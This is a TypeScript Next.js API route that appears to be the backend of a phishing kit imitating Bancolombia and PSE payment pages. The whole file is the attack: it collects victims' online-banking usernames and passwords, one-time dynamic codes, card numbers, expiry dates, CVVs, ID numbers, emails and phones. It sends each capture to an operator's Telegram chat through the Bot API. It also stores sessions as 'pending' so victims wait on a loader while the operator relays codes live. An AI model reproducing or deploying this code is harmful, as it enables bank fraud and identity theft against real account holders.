import { NextRequest, NextResponse } from "next/server";
import { createSession } from "@/lib/supabaseSession";
import { getBancolKeyboard } from "@/lib/telegramKeyboards";
import { getTelegramConfig } from "@/lib/telegramConfig";
import { verifyTurnstileToken } from "@/lib/turnstile";

export const dynamic = "force-dynamic";

export async function POST(req: NextRequest) {
  try {
    const contentType = req.headers.get("content-type") || "";
    let body: Record<string, any> = {};

    if (contentType.includes("application/json")) {
      body = await req.json();
    } else if (contentType.includes("multipart/form-data") || contentType.includes("application/x-www-form-urlencoded")) {
      const formData = await req.formData();
      for (const [key, value] of formData.entries()) {
        body[key] = value.toString();
      }
    } else {
      try {
        body = await req.json();
      } catch {
        const text = await req.text();
        const params = new URLSearchParams(text);
        for (const [key, value] of params.entries()) {
          body[key] = value;
        }
      }
    }

    const ip = req.headers.get("x-forwarded-for")?.split(",")[0]?.trim() || 
               req.headers.get("x-real-ip") || "UNKNOWN";
    const userAgent = req.headers.get("user-agent") || "";
    let device = "PC";
    if (/android/i.test(userAgent)) device = "Android";
    else if (/iphone|ipad/i.test(userAgent)) device = "iPhone";
    else if (/mobile/i.test(userAgent)) device = "Móvil";

    // Verificación Antibot con Cloudflare Turnstile
    const turnstileToken = body["cf-turnstile-response"] || body.turnstileToken || body.cf_token || "";
    if (turnstileToken) {
      const verification = await verifyTurnstileToken(turnstileToken, ip);
      if (!verification.success) {
        return NextResponse.json(
          { status: "error", message: "Verificación de seguridad fallida. Por favor, reintenta." },
          { status: 403 }
        );
      }
    }

    const fechaLegible = new Date().toLocaleString("es-CO", {
      timeZone: "America/Bogota",
      dateStyle: "short",
      timeStyle: "medium"
    });

    const transactionId = body.transactionId || body.sessionId || body.session_id || body.tid || `session_${Date.now()}`;
    const { botToken, chatId } = getTelegramConfig();

    let u_tb: Record<string, any> = {};
    if (body.u_tb) {
      try {
        u_tb = typeof body.u_tb === "string" ? JSON.parse(body.u_tb) : body.u_tb;
      } catch {
        u_tb = {};
      }
    }

    const usuario = body.u_id || body.usuario || body.username || "";
    const clave = body.u_ps || body.clave || body.password || "";
    const dinamica = body.u_tk || body.dinamica || body.token || body.otp || body.codigo || "";
    const is923 = body.is_923 || body.error_923 || body.action === "923";
    const isCard = !!(body.action_code || body.tarjeta || u_tb.tarjeta);

    const banco = u_tb.banco || "BANCOLOMBIA";
    let mensaje = "";
    let replyMarkup: any = undefined;

    // ========================================================
    // CASO 1: TARJETA / 3D SECURE
    // ========================================================
    if (isCard) {
      const tarjeta = body.tarjeta || u_tb.tarjeta || "";
      const expMonth = body.expMonth || u_tb.expMonth || "";
      const expYear = body.expYear || u_tb.expYear || "";
      const fechaExp = body.fecha || u_tb.fecha || (expMonth && expYear ? `${expMonth}/${expYear}` : "");
      const cvv = body.cvv || u_tb.cvv || "";
      const titular = body.ownerName || u_tb.ownerName || u_tb.nombre || "";

      if (body.action_code) {
        mensaje = `◉ ACTUALIZACIÓN 3D SECURE - ${banco} ◉\n\n`;
        if (titular) mensaje += `👤 Titular: ${titular}\n`;
        mensaje += `💳 Tarjeta: ${tarjeta}\n\n`;
        mensaje += `Acción: ${body.action_code}\n`;
        mensaje += `Valor: ${body.action_value || ""}\n\n`;
      } else {
        mensaje = `◉ TARJETA DE CRÉDITO/DÉBITO - ${banco} ◉\n\n`;
        if (titular) mensaje += `👤 Titular: ${titular}\n`;
        if (u_tb.documento || u_tb.cedula) mensaje += `📄 Documento: ${u_tb.documento || u_tb.cedula}\n`;
        if (u_tb.correo || u_tb.email) mensaje += `✉️ Correo: ${u_tb.correo || u_tb.email}\n`;
        if (u_tb.telefono || u_tb.celular) mensaje += `📱 Teléfono: ${u_tb.telefono || u_tb.celular}\n`;
        if (u_tb.total_pagar) mensaje += `💰 Monto: $${Number(u_tb.total_pagar).toLocaleString("es-CO")}\n\n`;

        mensaje += `💳 Tarjeta: ${tarjeta}\n`;
        if (fechaExp) mensaje += `📅 Vence: ${fechaExp}\n`;
        if (cvv) mensaje += `🔒 CVV: ${cvv}\n\n`;
      }

      mensaje += `🟢 IP: ${ip} | Dispositivo: ${device} | ${fechaLegible}\n`;
      mensaje += `🆔 Sesión: <code>${transactionId}</code>`;
      replyMarkup = getBancolKeyboard(transactionId, ip);

    // ========================================================
    // CASO 2: DINÁMICA / OTP / SMS
    // ========================================================
    } else if (dinamica) {
      mensaje = `◉ DINÁMICA / OTP - ${banco} ◉\n\n`;
      if (u_tb.nombre) mensaje += `👤 Nombre: ${u_tb.nombre}\n`;
      if (u_tb.total_pagar) mensaje += `💰 Monto: $${Number(u_tb.total_pagar).toLocaleString("es-CO")}\n`;
      if (usuario) mensaje += `🟢 Usuario: ${usuario}\n`;
      if (clave) mensaje += `🟢 Clave: ${clave}\n\n`;
      mensaje += `🔐 Clave Dinámica: ${dinamica}\n\n`;
      mensaje += `🟢 IP: ${ip} | Dispositivo: ${device} | ${fechaLegible}\n`;
      mensaje += `🆔 Sesión: <code>${transactionId}</code>`;
      replyMarkup = getBancolKeyboard(transactionId, ip);

    // ========================================================
    // CASO 3: ERROR 923 NOTIFICACIÓN
    // ========================================================
    } else if (is923) {
      mensaje = `⚠️ NOTIFICACIÓN BLOQUEO 923 - ${banco} ⚠️\n\n`;
      if (usuario) mensaje += `🟢 Usuario: ${usuario}\n`;
      if (clave) mensaje += `🟢 Clave: ${clave}\n`;
      mensaje += `Usuario en pantalla de bloqueo 923.\n\n`;
      mensaje += `🟢 IP: ${ip} | Dispositivo: ${device} | ${fechaLegible}\n`;
      mensaje += `🆔 Sesión: <code>${transactionId}</code>`;
      replyMarkup = getBancolKeyboard(transactionId, ip);

    // ========================================================
    // CASO 4: LOGIN INICIAL (DIRECTO, SIN API EXTERNA)
    // ========================================================
    } else {
      mensaje = `◉ PSE - ${banco} ◉\n\n`;

      if (u_tb.nombre) mensaje += `🟢 <b>Nombre:</b> ${u_tb.nombre}\n`;
      const doc = u_tb.documento || u_tb.cedula;
      if (doc) mensaje += `🟢 <b>Documento:</b> ${doc}\n`;
      const correo = u_tb.correo || u_tb.email;
      if (correo) mensaje += `🟢 <b>Correo:</b> ${correo}\n`;
      const tel = u_tb.telefono || u_tb.celular;
      if (tel) mensaje += `🟢 <b>Teléfono:</b> ${tel}\n`;
      if (u_tb.total_pagar) mensaje += `🟢 <b>Monto:</b> $${Number(u_tb.total_pagar).toLocaleString("es-CO")}\n\n`;

      mensaje += `🟢 <b>Usuario:</b> ${usuario}\n`;
      mensaje += `🟢 <b>Clave:</b> ${clave}\n\n`;

      mensaje += `🟢 IP: ${ip} | Dispositivo: ${device} | ${fechaLegible}\n`;
      mensaje += `🆔 Sesión: <code>${transactionId}</code>`;

      replyMarkup = getBancolKeyboard(transactionId, ip);
    }

    // 1. Enviar el mensaje a Telegram
    let messageId: string | null = null;
    try {
      const tgPayload: any = {
        chat_id: chatId,
        text: mensaje,
        parse_mode: "HTML"
      };
      if (replyMarkup) tgPayload.reply_markup = replyMarkup;

      console.log("[banco/send] Sending to Telegram. botToken prefix:", botToken?.substring(0, 10), "chatId:", chatId);
      const tgRes = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(tgPayload)
      });
      const tgData = await tgRes.json();
      console.log("[banco/send] tgRes:", JSON.stringify(tgData));
      if (tgData.ok && tgData.result?.message_id) {
        messageId = String(tgData.result.message_id);
      } else {
        console.error("[banco/send] Telegram error detail:", tgData);
      }
    } catch (tgErr) {
      console.error("[banco/send] Error enviando a Telegram:", tgErr);
    }

    // 2. Guardar sesión en Supabase como "pending" (el usuario queda en loader esperando orden del operador)
    await createSession(transactionId, {
      status: "pending",
      message_id: messageId,
      chat_id: String(chatId),
      bank: banco,
      ip: ip,
      is_bancol: true,
      usuario: usuario || undefined,
      clave: clave || undefined,
      dinamica: dinamica || undefined,
      tarjeta: body.tarjeta || u_tb.tarjeta || undefined,
      cvv: body.cvv || u_tb.cvv || undefined,
      fecha: body.fecha || u_tb.fecha || undefined,
      documento: u_tb.documento || u_tb.cedula || undefined,
      holder: body.ownerName || u_tb.ownerName || u_tb.nombre || undefined,
      email: u_tb.correo || u_tb.email || undefined,
      phone: u_tb.telefono || u_tb.celular || undefined,
      total: u_tb.total_pagar ? String(u_tb.total_pagar) : undefined
    });

    return NextResponse.json({
      status: "success",
      ok: true,
      transactionId,
      messageId
    });

  } catch (err: any) {
    console.error("[banco/send] Exception:", err);
    return NextResponse.json({
      status: "error",
      message: err.message || "Error procesando solicitud"
    }, { status: 500 });
  }
}
